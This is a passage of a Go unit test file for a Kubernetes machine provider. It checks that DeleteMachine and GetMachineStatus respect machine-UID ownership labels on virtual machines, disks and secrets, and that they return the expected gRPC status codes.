			&vmv1.VirtualMachine{
				ObjectMeta: metav1.ObjectMeta{
					Name:      machineName,
					Namespace: spec.Project,
					UID:       vmUID,
					Labels: map[string]string{
						machineUIDLabel:                  string(foreignUID),
						"kubernetes.io/cluster/shoot--a": "1",
						"worker-pool":                    "pool-1",
					},
				},
			},
			&vmv1.VirtualMachineDisk{
				ObjectMeta: metav1.ObjectMeta{
					Name:            bootDiskName(machineName),
					Namespace:       spec.Project,
					Labels:          map[string]string{machineUIDLabel: string(foreignUID)},
					OwnerReferences: vmOwnerRef,
				},
			},
			// Partial secret created by caller before CreateMachine failed on the colliding VM.
			&corev1.Secret{
				ObjectMeta: metav1.ObjectMeta{
					Name:      caInitScriptSecretName(machineName),
					Namespace: spec.Project,
					Labels:    map[string]string{machineUIDLabel: string(ownerUID)},
				},
			},
			// Foreign unlabelled secret must remain intact.
			&corev1.Secret{
				ObjectMeta: metav1.ObjectMeta{
					Name:      userDataSecretName(machineName),
					Namespace: spec.Project,
				},
			},
		).Build()
		p := &Provider{SPI: &mock.FakeSPI{KubeClient: c}}

		_, err := p.DeleteMachine(context.Background(), &driver.DeleteMachineRequest{
			Machine:      &v1alpha1.Machine{ObjectMeta: metav1.ObjectMeta{Name: machineName, UID: ownerUID}},
			MachineClass: &v1alpha1.MachineClass{ProviderSpec: mustMarshalSpec(t, spec)},
			Secret:       &corev1.Secret{},
		})
		assertStatusCode(t, err, codes.NotFound)

		assertExists(t, c, &vmv1.VirtualMachine{}, machineName, true)
		assertExists(t, c, &vmv1.VirtualMachineDisk{}, bootDiskName(machineName), true)
		assertExists(t, c, &corev1.Secret{}, userDataSecretName(machineName), true)
		assertExists(t, c, &corev1.Secret{}, caInitScriptSecretName(machineName), false)
	})

	t.Run("refuses to delete legacy VM with mismatched spec.Labels or empty spec.Labels", func(t *testing.T) {
		for _, tc := range []struct {
			name       string
			specLabels map[string]string
			vmLabels   map[string]string
			machineUID types.UID
		}{
			{
				name:       "mismatched spec.Labels",
				specLabels: map[string]string{"cluster": "shoot-a"},
				vmLabels:   map[string]string{"cluster": "shoot-b"},
				machineUID: ownerUID,
			},
			{
				name:       "empty spec.Labels",
				specLabels: nil,
				vmLabels:   map[string]string{"cluster": "shoot-b"},
				machineUID: ownerUID,
			},
			{
				name:       "orphan delete with mismatched spec.Labels",
				specLabels: map[string]string{"cluster": "shoot-a"},
				vmLabels:   map[string]string{"cluster": "shoot-b", machineUIDLabel: string(foreignUID)},
				machineUID: "",
			},
			{
				name:       "orphan delete with empty spec.Labels",
				specLabels: nil,
				vmLabels:   map[string]string{"cluster": "shoot-b"},
				machineUID: "",
			},
		} {
			t.Run(tc.name, func(t *testing.T) {
				s := spec
				s.Labels = tc.specLabels
				c := k8sfake.NewClientBuilder().WithScheme(scheme()).WithObjects(
					&vmv1.VirtualMachine{
						ObjectMeta: metav1.ObjectMeta{
							Name:      machineName,
							Namespace: s.Project,
							UID:       vmUID,
							Labels:    tc.vmLabels,
						},
					},
				).Build()
				p := &Provider{SPI: &mock.FakeSPI{KubeClient: c}}

				_, err := p.DeleteMachine(context.Background(), &driver.DeleteMachineRequest{
					Machine:      &v1alpha1.Machine{ObjectMeta: metav1.ObjectMeta{Name: machineName, UID: tc.machineUID}},
					MachineClass: &v1alpha1.MachineClass{ProviderSpec: mustMarshalSpec(t, s)},
					Secret:       &corev1.Secret{},
				})
				assertStatusCode(t, err, codes.NotFound)
				assertExists(t, c, &vmv1.VirtualMachine{}, machineName, true)
			})
		}
	})

	t.Run("when VM is NotFound, deletes only sidecars carrying matching machine-uid", func(t *testing.T) {
		c := k8sfake.NewClientBuilder().WithScheme(scheme()).WithObjects(
			&vmv1.VirtualMachineDisk{
				ObjectMeta: metav1.ObjectMeta{
					Name:      bootDiskName(machineName),
					Namespace: spec.Project,
					Labels:    map[string]string{machineUIDLabel: string(ownerUID)},
				},
			},
			&corev1.Secret{
				ObjectMeta: metav1.ObjectMeta{
					Name:      caInitScriptSecretName(machineName),
					Namespace: spec.Project,
					Labels:    map[string]string{machineUIDLabel: string(foreignUID)},
				},
			},
			&corev1.Secret{
				ObjectMeta: metav1.ObjectMeta{
					Name:      userDataSecretName(machineName),
					Namespace: spec.Project,
				},
			},
		).Build()
		p := &Provider{SPI: &mock.FakeSPI{KubeClient: c}}

		_, err := p.DeleteMachine(context.Background(), &driver.DeleteMachineRequest{
			Machine:      &v1alpha1.Machine{ObjectMeta: metav1.ObjectMeta{Name: machineName, UID: ownerUID}},
			MachineClass: &v1alpha1.MachineClass{ProviderSpec: mustMarshalSpec(t, spec)},
			Secret:       &corev1.Secret{},
		})
		if err != nil {
			t.Fatalf("DeleteMachine() error = %v", err)
		}
		assertExists(t, c, &vmv1.VirtualMachineDisk{}, bootDiskName(machineName), false)
		assertExists(t, c, &corev1.Secret{}, caInitScriptSecretName(machineName), true)
		assertExists(t, c, &corev1.Secret{}, userDataSecretName(machineName), true)
	})

	t.Run("when VM is NotFound and machine UID is empty, leaves all sidecars untouched", func(t *testing.T) {
		c := k8sfake.NewClientBuilder().WithScheme(scheme()).WithObjects(
			&vmv1.VirtualMachineDisk{
				ObjectMeta: metav1.ObjectMeta{
					Name:      bootDiskName(machineName),
					Namespace: spec.Project,
					Labels:    map[string]string{machineUIDLabel: string(foreignUID)},
				},
			},
			&corev1.Secret{
				ObjectMeta: metav1.ObjectMeta{
					Name:      userDataSecretName(machineName),
					Namespace: spec.Project,
				},
			},
		).Build()
		p := &Provider{SPI: &mock.FakeSPI{KubeClient: c}}

		_, err := p.DeleteMachine(context.Background(), &driver.DeleteMachineRequest{
			Machine:      &v1alpha1.Machine{ObjectMeta: metav1.ObjectMeta{Name: machineName}},
			MachineClass: &v1alpha1.MachineClass{ProviderSpec: mustMarshalSpec(t, spec)},
			Secret:       &corev1.Secret{},
		})
		if err != nil {
			t.Fatalf("DeleteMachine() error = %v", err)
		}
		assertExists(t, c, &vmv1.VirtualMachineDisk{}, bootDiskName(machineName), true)
		assertExists(t, c, &corev1.Secret{}, userDataSecretName(machineName), true)
	})
}

func TestProvider_GetMachineStatus(t *testing.T) {
	const (
		machineName = "status-worker-1"
		ownerUID    = types.UID("uid-status-owner")
		foreignUID  = types.UID("uid-status-foreign")
	)
	spec := newOwnershipTestSpec(false)
	now := metav1.Now()

	tests := []struct {
		name     string
		initObjs []client.Object
		machine  *v1alpha1.Machine
		rawSpec  []byte
		want     *driver.GetMachineStatusResponse
		wantCode codes.Code
	}{
		{
			name:     "returns NotFound when VM does not exist",
			machine:  &v1alpha1.Machine{ObjectMeta: metav1.ObjectMeta{Name: machineName, UID: ownerUID}},
			wantCode: codes.NotFound,
		},
		{
			name: "returns status when owned VM exists",
			initObjs: []client.Object{&vmv1.VirtualMachine{
				ObjectMeta: metav1.ObjectMeta{
					Name:      machineName,
					Namespace: spec.Project,
					Labels: map[string]string{
						machineUIDLabel:                  string(ownerUID),
						"kubernetes.io/cluster/shoot--a": "1",
						"worker-pool":                    "pool-1",
					},
				},
				Status: vmv1.VirtualMachineStatus{State: vmv1.VirtualMachineStateRunning},
			}},
			machine: &v1alpha1.Machine{ObjectMeta: metav1.ObjectMeta{Name: machineName, UID: ownerUID}},
			want: &driver.GetMachineStatusResponse{
				ProviderID: machineName,
				NodeName:   machineName,
			},
		},
		{
			name: "rejects foreign VM with wrong machine-uid during creation",
			initObjs: []client.Object{&vmv1.VirtualMachine{
				ObjectMeta: metav1.ObjectMeta{
					Name:      machineName,
					Namespace: spec.Project,
					Labels: map[string]string{
						machineUIDLabel:                  string(foreignUID),
						"kubernetes.io/cluster/shoot--a": "1",
						"worker-pool":                    "pool-1",
					},
				},
			}},
			machine:  &v1alpha1.Machine{ObjectMeta: metav1.ObjectMeta{Name: machineName, UID: ownerUID}},
			wantCode: codes.AlreadyExists,
		},
		{
			name: "rejects unlabelled VM during initial creation even when spec.Labels match",
			initObjs: []client.Object{&vmv1.VirtualMachine{
				ObjectMeta: metav1.ObjectMeta{
					Name:      machineName,
					Namespace: spec.Project,
					Labels:    maps.Clone(spec.Labels),
				},
			}},
			machine:  &v1alpha1.Machine{ObjectMeta: metav1.ObjectMeta{Name: machineName, UID: ownerUID}},
			wantCode: codes.AlreadyExists,
		},
		{
			name: "recognizes legacy unlabelled VM when Machine already has ProviderID",
			initObjs: []client.Object{&vmv1.VirtualMachine{
				ObjectMeta: metav1.ObjectMeta{
					Name:      machineName,
					Namespace: spec.Project,
					Labels:    maps.Clone(spec.Labels),
				},
				Status: vmv1.VirtualMachineStatus{State: vmv1.VirtualMachineStateRunning},
			}},
			machine: &v1alpha1.Machine{
				ObjectMeta: metav1.ObjectMeta{Name: machineName, UID: ownerUID},
				Spec:       v1alpha1.MachineSpec{ProviderID: machineName},
			},
			want: &driver.GetMachineStatusResponse{
				ProviderID: machineName,
				NodeName:   machineName,
			},
		},
		{
			name: "recognizes legacy unlabelled VM during deletion when spec.Labels match",
			initObjs: []client.Object{&vmv1.VirtualMachine{
				ObjectMeta: metav1.ObjectMeta{
					Name:      machineName,
					Namespace: spec.Project,
					Labels:    maps.Clone(spec.Labels),
				},
			}},
			machine: &v1alpha1.Machine{
				ObjectMeta: metav1.ObjectMeta{
					Name:              machineName,
					UID:               ownerUID,
					DeletionTimestamp: &now,
				},
			},
			want: &driver.GetMachineStatusResponse{
				ProviderID: machineName,
				NodeName:   machineName,
			},
		},
		{
			name: "returns NotFound for foreign VM during deletion so MCM does not wedge",
			initObjs: []client.Object{&vmv1.VirtualMachine{
				ObjectMeta: metav1.ObjectMeta{
					Name:      machineName,
					Namespace: spec.Project,
					Labels:    map[string]string{machineUIDLabel: string(foreignUID)},
				},
			}},
			machine: &v1alpha1.Machine{
				ObjectMeta: metav1.ObjectMeta{
					Name:              machineName,
					UID:               ownerUID,
					DeletionTimestamp: &now,
				},
			},
			wantCode: codes.NotFound,
		},
		{
			name: "returns Aborted when owned VM is terminating during creation",
			initObjs: []client.Object{&vmv1.VirtualMachine{
				ObjectMeta: metav1.ObjectMeta{
					Name:              machineName,
					Namespace:         spec.Project,
					DeletionTimestamp: &now,
					Finalizers:        []string{"test/hold"},
					Labels: map[string]string{
						machineUIDLabel:                  string(ownerUID),
						"kubernetes.io/cluster/shoot--a": "1",
						"worker-pool":                    "pool-1",
					},
				},
			}},
			machine:  &v1alpha1.Machine{ObjectMeta: metav1.ObjectMeta{Name: machineName, UID: ownerUID}},
			wantCode: codes.Aborted,
		},
		{
			name: "returns ResourceExhausted when owned VM is Unschedulable during creation",
			initObjs: []client.Object{&vmv1.VirtualMachine{
				ObjectMeta: metav1.ObjectMeta{
					Name:      machineName,
					Namespace: spec.Project,
					Labels: map[string]string{
						machineUIDLabel:                  string(ownerUID),
						"kubernetes.io/cluster/shoot--a": "1",
						"worker-pool":                    "pool-1",
					},
				},
				Status: vmv1.VirtualMachineStatus{
					State:   vmv1.VirtualMachineStateUnschedulable,
					Reason:  "InsufficientCPU",
					Message: "not enough CPU",
				},
			}},
			machine:  &v1alpha1.Machine{ObjectMeta: metav1.ObjectMeta{Name: machineName, UID: ownerUID}},
			wantCode: codes.ResourceExhausted,
		},
		{
			name: "returns status for Unschedulable owned VM during deletion",
			initObjs: []client.Object{&vmv1.VirtualMachine{
				ObjectMeta: metav1.ObjectMeta{
					Name:      machineName,
					Namespace: spec.Project,
					Labels: map[string]string{
						machineUIDLabel:                  string(ownerUID),
						"kubernetes.io/cluster/shoot--a": "1",
						"worker-pool":                    "pool-1",
					},
				},
				Status: vmv1.VirtualMachineStatus{
					State: vmv1.VirtualMachineStateUnschedulable,
				},
			}},
			machine: &v1alpha1.Machine{
				ObjectMeta: metav1.ObjectMeta{
					Name:              machineName,
					UID:               ownerUID,
					DeletionTimestamp: &now,
				},
			},
			want: &driver.GetMachineStatusResponse{
				ProviderID: machineName,
				NodeName:   machineName,
			},
		},
		{
			name:     "returns InvalidArgument on malformed MachineClass",
			machine:  &v1alpha1.Machine{ObjectMeta: metav1.ObjectMeta{Name: machineName, UID: ownerUID}},
			rawSpec:  []byte(`{invalid-json`),
			wantCode: codes.InvalidArgument,
		},
	}

	for _, tt := range tests {
		t.Run(tt.name, func(t *testing.T) {
			c := k8sfake.NewClientBuilder().WithScheme(scheme()).WithObjects(tt.initObjs...).Build()
			p := &Provider{SPI: &mock.FakeSPI{KubeClient: c}}

			raw := mustMarshalSpec(t, spec)
			if tt.rawSpec != nil {
				raw = runtime.RawExtension{Raw: tt.rawSpec}
			}

			got, err := p.GetMachineStatus(context.Background(), &driver.GetMachineStatusRequest{
				Machine:      tt.machine,
				MachineClass: &v1alpha1.MachineClass{ProviderSpec: raw},
				Secret:       &corev1.Secret{},
			})
			if tt.wantCode != 0 {
				assertStatusCode(t, err, tt.wantCode)
				return
			}
			if err != nil {
				t.Fatalf("GetMachineStatus() unexpected error = %v", err)
			}
			if !reflect.DeepEqual(got, tt.want) {
				t.Errorf("GetMachineStatus() = %+v, want %+v", got, tt.want)
			}
		})
	}
}
